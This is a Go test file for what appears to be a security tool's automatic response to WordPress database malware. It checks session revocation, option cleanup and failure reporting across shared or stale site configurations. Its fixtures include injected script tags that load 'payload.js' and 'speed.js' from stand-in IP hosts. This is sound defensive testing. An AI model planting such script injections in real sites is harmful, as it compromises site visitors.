package checks

import (
	"context"
	"errors"
	"slices"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/config"
	"github.com/pidginhost/csm/internal/mysqlclient"
)

func sharedDatabaseConfig(prefix, password, extra string) string {
	return "<?php\ndefine('DB_NAME', 'alice_db');\ndefine('DB_USER', 'alice_u');\ndefine('DB_PASSWORD', '" + password + "');\n" +
		extra + "$table_prefix = '" + prefix + "';\n"
}

const (
	sharedDatabaseSession = `a:1:{s:1:"t";a:1:{s:2:"ip";s:12:"198.51.100.9";}}`
	sharedDatabaseScript  = `<script src="http://192.0.2.1/payload.js"></script>`
)

// A finding names the tables it came from. Another site in the same database
// must not be changed in its place.
func TestDBResponseActsOnTheSiteOfTheFinding(t *testing.T) {
	const (
		main  = "/home/alice/public_html/wp-config.php"
		shop  = "/home/alice/public_html/shop/wp-config.php"
		other = "/home/aaron/public_html/wp-config.php"
	)
	network := "define('MULTISITE', true);\n"
	for _, tc := range []struct {
		name, prefix string
		installs     map[string]string
		wantUsers    string
	}{
		{"second site in one database", "shop_", map[string]string{
			main: sharedDatabaseConfig("wp_", "current", ""), shop: sharedDatabaseConfig("shop_", "current", ""),
		}, "shop_usermeta"},
		{"blog of a network", "wp_2_", map[string]string{main: sharedDatabaseConfig("wp_", "current", network)}, "wp_usermeta"},
		{"old copy with a stale password", "wp_", map[string]string{
			main: sharedDatabaseConfig("wp_", "stale", ""), shop: sharedDatabaseConfig("wp_", "current", ""),
		}, "wp_usermeta"},
		{"another account names the database", "wp_", map[string]string{
			other: sharedDatabaseConfig("wp_", "foreign", ""), main: sharedDatabaseConfig("wp_", "current", ""),
		}, "wp_usermeta"},
		{"finding without a prefix", "", map[string]string{main: sharedDatabaseConfig("wp_", "current", "")}, "wp_usermeta"},
		{"no such site", "blog_", map[string]string{main: sharedDatabaseConfig("wp_", "current", "")}, ""},
		{"blog of a single site", "wp_2_", map[string]string{main: sharedDatabaseConfig("wp_", "current", "")}, ""},
	} {
		for _, check := range []string{"db_siteurl_hijack", "db_options_injection"} {
			t.Run(tc.name+"/"+check, func(t *testing.T) {
				withDatabaseCoverageInstalls(t, tc.installs, nil)
				options := tc.prefix + "options"
				if tc.prefix == "" {
					options = "wp_options"
				}
				var writes []string
				run := func(creds mysqlclient.Creds, query string) error {
					if creds.Password == "foreign" {
						t.Errorf("used the login of another account: %s", query)
					}
					if creds.Password != "current" {
						return errors.New("access denied")
					}
					if !strings.HasPrefix(query, "SELECT ") {
						writes = append(writes, strings.Fields(strings.TrimPrefix(query, "INSERT "))[1])
					}
					return nil
				}
				mysqlclient.SetPerAccountQueryForTest(func(_ context.Context, creds mysqlclient.Creds, query string, _ ...any) ([]string, error) {
					if err := run(creds, query); err != nil {
						return nil, err
					}
					switch {
					case strings.HasPrefix(query, "SELECT option_value FROM "+options+" "):
						return []string{sharedDatabaseScript}, nil
					case strings.HasPrefix(query, "SELECT option_value "):
						return []string{"https://example.com"}, nil
					case strings.HasPrefix(query, "SELECT user_id, meta_value"):
						return []string{"1\t" + sharedDatabaseSession}, nil
					case strings.HasPrefix(query, "SELECT meta_value"):
						return []string{sharedDatabaseSession}, nil
					}
					return nil, nil
				})
				t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
				old := execSiteWrite
				t.Cleanup(func() { execSiteWrite = old })
				execSiteWrite = func(_ context.Context, creds mysqlclient.Creds, stmt string, _ ...any) (int64, error) {
					return 1, run(creds, stmt)
				}

				cfg := &config.Config{}
				cfg.AutoResponse.Enabled = true
				cfg.AutoResponse.CleanDatabase = true
				cfg.AutoResponse.DryRun = new(false)
				details := "Database: alice_db\n"
				if tc.prefix != "" {
					details += "Table prefix: " + tc.prefix + "\n"
				}
				want := []string{tc.wantUsers}
				if check == "db_siteurl_hijack" {
					details += "siteurl = " + sharedDatabaseScript
				} else {
					details += "Option: widget_text"
					want = append(want, options, options)
				}
				if tc.wantUsers == "" {
					want = nil
				}
				actions := AutoRespondDBMalware(cfg, []alert.Finding{{
					Check: check, Severity: alert.Critical, Message: "WordPress database compromise (account: alice)", Details: details,
				}})
				for i := range writes {
					writes[i] = strings.TrimPrefix(writes[i], "INTO ")
				}
				if !slices.Equal(writes, want) {
					t.Errorf("written tables = %q, want %q", writes, want)
				}
				if (len(actions) != 0) != (tc.wantUsers != "") {
					t.Errorf("actions = %+v", actions)
				}
			})
		}
	}
}

// Two servers can hold the same names. A clean namesake keeps its sessions.
func TestDBResponseLeavesTheCleanNamesakeAlone(t *testing.T) {
	withDatabaseCoverageInstalls(t, map[string]string{
		"/home/alice/public_html/wp-config.php":      sharedDatabaseConfig("wp_", "current", "define('DB_HOST', '192.0.2.20');\n"),
		"/home/alice/public_html/shop/wp-config.php": sharedDatabaseConfig("wp_", "current", "define('DB_HOST', '192.0.2.21');\n"),
	}, nil)
	var revoked []string
	mysqlclient.SetPerAccountQueryForTest(func(_ context.Context, creds mysqlclient.Creds, query string, _ ...any) ([]string, error) {
		switch {
		case strings.HasPrefix(query, "SELECT option_value"):
			if creds.Host == "192.0.2.21" {
				return []string{sharedDatabaseScript}, nil
			}
			return []string{"https://example.com"}, nil
		case strings.HasPrefix(query, "SELECT user_id, meta_value"):
			return []string{"1\t" + sharedDatabaseSession}, nil
		case strings.HasPrefix(query, "UPDATE "):
			revoked = append(revoked, creds.Host)
		}
		return nil, nil
	})
	t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
	old := execSiteWrite
	t.Cleanup(func() { execSiteWrite = old })
	execSiteWrite = func(_ context.Context, creds mysqlclient.Creds, _ string, _ ...any) (int64, error) {
		revoked = append(revoked, creds.Host)
		return 1, nil
	}
	cfg := &config.Config{}
	cfg.AutoResponse.Enabled = true
	cfg.AutoResponse.CleanDatabase = true
	cfg.AutoResponse.DryRun = new(false)
	AutoRespondDBMalware(cfg, []alert.Finding{{
		Check: "db_siteurl_hijack", Message: "WordPress siteurl contains malicious code (account: alice)",
		Details: "Database: alice_db\nTable prefix: wp_\nsiteurl = " + sharedDatabaseScript,
	}})
	if !slices.Equal(revoked, []string{"192.0.2.21"}) {
		t.Fatalf("revoked sessions on %q, want only the hijacked site", revoked)
	}
}

// A refused write leaves the attacker logged in, so it is no revocation.
func TestDBResponseReportsSessionsItCouldNotRevoke(t *testing.T) {
	for _, check := range []string{"db_siteurl_hijack", "db_options_injection"} {
		t.Run(check, func(t *testing.T) {
			withDatabaseCoverageInstalls(t, map[string]string{
				"/home/alice/public_html/wp-config.php": sharedDatabaseConfig("wp_", "current", ""),
			}, nil)
			mysqlclient.SetPerAccountQueryForTest(func(_ context.Context, _ mysqlclient.Creds, query string, _ ...any) ([]string, error) {
				switch {
				case strings.HasPrefix(query, "SELECT option_value"):
					return []string{sharedDatabaseScript}, nil
				case strings.HasPrefix(query, "SELECT user_id, meta_value"):
					return []string{"1\t" + sharedDatabaseSession, "7\t" + sharedDatabaseSession}, nil
				case strings.HasPrefix(query, "UPDATE ") && strings.Contains(query, "user_id=7 "):
					return nil, errors.New("UPDATE command denied")
				}
				return nil, nil
			})
			t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
			withOptionExec(t, func(stmt string, _ []any) (int64, error) {
				if strings.Contains(stmt, "user_id=7 ") {
					return 0, errors.New("UPDATE command denied")
				}
				return 1, nil
			})
			cfg := &config.Config{}
			cfg.AutoResponse.Enabled = true
			cfg.AutoResponse.CleanDatabase = true
			cfg.AutoResponse.DryRun = new(false)
			var messages []string
			for _, action := range AutoRespondDBMalware(cfg, []alert.Finding{{
				Check: check, Message: "WordPress database compromise (account: alice)",
				Details: "Database: alice_db\nTable prefix: wp_\nOption: widget_text\nsiteurl = " + sharedDatabaseScript,
			}}) {
				if strings.Contains(action.Message, "evoke") {
					messages = append(messages, action.Message)
				}
			}
			if len(messages) != 2 || !strings.Contains(messages[0], "Revoked 1 ") ||
				!strings.Contains(messages[1], "failed to revoke") || !strings.Contains(messages[1], "1 WordPress users") || !strings.Contains(messages[1], "user IDs: 7)") {
				t.Fatalf("messages = %q, want one revocation and one failure for user 7", messages)
			}
		})
	}
}

// A session list CSM cannot read may name an attacker who stays logged in.
func TestDBResponseReportsSessionsItCouldNotList(t *testing.T) {
	const (
		first  = "/home/alice/public_html/old/wp-config.php"
		second = "/home/alice/public_html/wp-config.php"
	)
	current := sharedDatabaseConfig("wp_", "current", "")
	noSessions := sharedDatabaseConfig("wp_", "no-sessions", "")
	stale := sharedDatabaseConfig("wp_", "stale", "")
	for _, tc := range []struct {
		name     string
		installs map[string]string
		clean    bool
		want     int
	}{
		{"sessions read", map[string]string{second: current}, true, 0},
		{"session list refused", map[string]string{second: noSessions}, true, 1},
		{"session list refused, cleanup muted", map[string]string{second: noSessions}, false, 1},
		{"old copy tried first", map[string]string{first: stale, second: current}, true, 0},
		{"old copy tried last", map[string]string{first: current, second: stale}, true, 0},
	} {
		for _, check := range []string{"db_siteurl_hijack", "db_options_injection"} {
			t.Run(tc.name+"/"+check, func(t *testing.T) {
				withDatabaseCoverageInstalls(t, tc.installs, nil)
				mysqlclient.SetPerAccountQueryForTest(func(_ context.Context, creds mysqlclient.Creds, query string, _ ...any) ([]string, error) {
					if creds.Password == "stale" {
						return nil, errors.New("access denied")
					}
					switch {
					case strings.HasPrefix(query, "SELECT option_value"):
						return []string{sharedDatabaseScript}, nil
					case creds.Password == "no-sessions":
						return nil, context.DeadlineExceeded
					case strings.HasPrefix(query, "SELECT user_id, meta_value"):
						return []string{"1\t" + sharedDatabaseSession}, nil
					}
					return nil, nil
				})
				t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
				withOptionExec(t, func(string, []any) (int64, error) { return 1, nil })
				f := alert.Finding{
					Check: check, Message: "WordPress database compromise (account: alice)",
					Details: "Database: alice_db\nTable prefix: wp_\nOption: widget_text\nsiteurl = " + sharedDatabaseScript,
				}
				handle := handleSiteurlHijack
				if check == "db_options_injection" {
					handle = handleMaliciousOption
				}
				got := 0
				for _, action := range handle(liveConfig(), f, tc.clean) {
					if strings.Contains(action.Message, "could not read the WordPress sessions") {
						got++
					}
				}
				if got != tc.want {
					t.Fatalf("session read failures = %d, want %d", got, tc.want)
				}
			})
		}
	}
}

// With no copy of a site readable, nothing says its sessions were handled.
func TestDBResponseReportsAnUnreachableHijackedSite(t *testing.T) {
	withDatabaseCoverageInstalls(t, map[string]string{
		"/home/alice/public_html/old/wp-config.php": sharedDatabaseConfig("wp_", "stale", ""),
		"/home/alice/public_html/wp-config.php":     sharedDatabaseConfig("wp_", "older", ""),
	}, nil)
	mysqlclient.SetPerAccountQueryForTest(func(context.Context, mysqlclient.Creds, string, ...any) ([]string, error) {
		return nil, errors.New("access denied")
	})
	t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
	actions := handleSiteurlHijack(liveConfig(), alert.Finding{
		Check: "db_siteurl_hijack", Message: "WordPress siteurl contains malicious code (account: alice)",
		Details: "Database: alice_db\nTable prefix: wp_\nsiteurl = " + sharedDatabaseScript,
	}, true)
	if len(actions) != 1 || !strings.Contains(actions[0].Message, "could not read the WordPress sessions") {
		t.Fatalf("actions = %+v, want one read failure", actions)
	}
}

// An option CSM cannot read may still hold the script the finding names.
func TestDBResponseReportsAnOptionItCouldNotRead(t *testing.T) {
	const (
		first  = "/home/alice/public_html/old/wp-config.php"
		second = "/home/alice/public_html/wp-config.php"
	)
	current := sharedDatabaseConfig("wp_", "current", "")
	gone := sharedDatabaseConfig("wp_", "gone", "")
	stale := sharedDatabaseConfig("wp_", "stale", "")
	older := sharedDatabaseConfig("wp_", "older", "")
	elsewhere := strings.Replace(stale, "<?php\n", "<?php\ndefine('DB_HOST', '192.0.2.7');\n", 1)
	for _, tc := range []struct {
		name     string
		installs map[string]string
		clean    bool
		want     int
	}{
		{"option read", map[string]string{second: current}, true, 0},
		{"option refused", map[string]string{second: stale}, true, 1},
		{"option refused, cleanup muted", map[string]string{second: stale}, false, 1},
		{"no copy answers", map[string]string{first: stale, second: older}, true, 1},
		{"old copy tried first", map[string]string{first: stale, second: current}, true, 0},
		{"old copy tried last", map[string]string{first: current, second: stale}, true, 0},
		{"option gone, old copy refused", map[string]string{first: stale, second: gone}, true, 0},
		{"other server refused", map[string]string{first: elsewhere, second: current}, true, 1},
	} {
		t.Run(tc.name, func(t *testing.T) {
			withDatabaseCoverageInstalls(t, tc.installs, nil)
			mysqlclient.SetPerAccountQueryForTest(func(_ context.Context, creds mysqlclient.Creds, query string, _ ...any) ([]string, error) {
				switch {
				case creds.Password == "stale" || creds.Password == "older":
					return nil, errors.New("access denied")
				case creds.Password == "current" && strings.HasPrefix(query, "SELECT option_value"):
					return []string{sharedDatabaseScript}, nil
				}
				return nil, nil
			})
			t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
			withOptionExec(t, func(string, []any) (int64, error) { return 1, nil })
			f := alert.Finding{
				Check: "db_options_injection", Message: "WordPress database compromise (account: alice)",
				Details: "Database: alice_db\nTable prefix: wp_\nOption: widget_text",
			}
			got := 0
			for _, action := range handleMaliciousOption(liveConfig(), f, tc.clean) {
				if strings.Contains(action.Message, "could not read option 'widget_text'") {
					got++
				}
			}
			if got != tc.want {
				t.Fatalf("option read failures = %d, want %d", got, tc.want)
			}
		})
	}
}

// A script CSM found but could not remove must not go unreported.
func TestDBResponseReportsAnOptionItCouldNotClean(t *testing.T) {
	const config1 = "/home/alice/public_html/wp-config.php"
	escaped := `{"cdn_setup_err":"<script src=http:\/\/198.51.100.7\/speed.js><\/script>"}`
	for _, tc := range []struct {
		name, value, refuse, want string
		rows                      int64
		clean                     bool
	}{
		{name: "cleaned", value: sharedDatabaseScript, rows: 1, clean: true},
		{name: "backup refused", value: sharedDatabaseScript, refuse: "INSERT", rows: 1, clean: true, want: "back up"},
		{name: "write refused", value: sharedDatabaseScript, refuse: "UPDATE wp_options", rows: 1, clean: true, want: "write"},
		{name: "changed meanwhile", value: sharedDatabaseScript, clean: true, want: "changed"},
		{name: "cleaner refuses", value: escaped, rows: 1, clean: true, want: "unchanged"},
		{name: "cleanup muted", value: escaped, rows: 1},
		{name: "ordinary option", value: "<p>hello</p>", rows: 1, clean: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			withDatabaseCoverageInstalls(t, map[string]string{config1: sharedDatabaseConfig("wp_", "current", "")}, nil)
			mysqlclient.SetPerAccountQueryForTest(func(_ context.Context, _ mysqlclient.Creds, query string, _ ...any) ([]string, error) {
				if strings.HasPrefix(query, "SELECT option_value") {
					return []string{strings.ReplaceAll(tc.value, `\`, `\\`)}, nil
				}
				return nil, nil
			})
			t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
			withOptionExec(t, func(stmt string, _ []any) (int64, error) {
				if tc.refuse != "" && strings.HasPrefix(stmt, tc.refuse) {
					return 0, errors.New("denied")
				}
				return tc.rows, nil
			})
			f := alert.Finding{
				Check: "db_options_injection", Message: "WordPress database compromise (account: alice)",
				Details: "Database: alice_db\nTable prefix: wp_\nOption: widget_text",
			}
			var got []alert.Finding
			for _, action := range handleMaliciousOption(liveConfig(), f, tc.clean) {
				if strings.Contains(action.Message, "could not clean option 'widget_text'") {
					got = append(got, action)
				}
			}
			if tc.want == "" {
				if len(got) != 0 {
					t.Fatalf("clean failure reported: %+v", got)
				}
				return
			}
			if len(got) != 1 || got[0].Severity != alert.Warning || got[0].Check != "auto_response" || !strings.Contains(got[0].Message, tc.want) {
				t.Fatalf("clean failures = %+v, want one warning with %q", got, tc.want)
			}
		})
	}
}
